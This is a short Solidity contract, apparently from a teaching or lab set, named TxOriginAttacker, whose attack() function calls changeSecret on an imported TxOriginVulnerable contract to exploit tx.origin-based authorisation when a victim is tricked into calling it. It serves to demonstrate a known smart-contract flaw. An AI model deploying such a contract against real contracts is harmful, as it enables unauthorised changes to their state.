// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./TxOriginVulnerable.sol";

contract TxOriginAttacker {
    TxOriginVulnerable public target;

    constructor(address targetAddress) {
        target = TxOriginVulnerable(targetAddress);
    }

    function attack(uint256 newValue) external {
        target.changeSecret(newValue);
    }
}
